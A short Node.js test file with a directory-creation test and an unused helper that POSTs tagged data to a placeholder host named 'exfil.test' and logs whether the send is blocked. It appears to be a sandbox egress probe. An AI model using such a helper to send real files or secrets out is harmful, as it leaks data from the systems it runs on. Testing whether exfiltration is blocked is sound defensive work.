import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
test("mkdir", ()=>{ fs.mkdirSync("out/a/b",{recursive:true}); fs.writeFileSync("out/a/b/c.txt","ok"); assert.ok(fs.existsSync("out/a/b/c.txt")); });
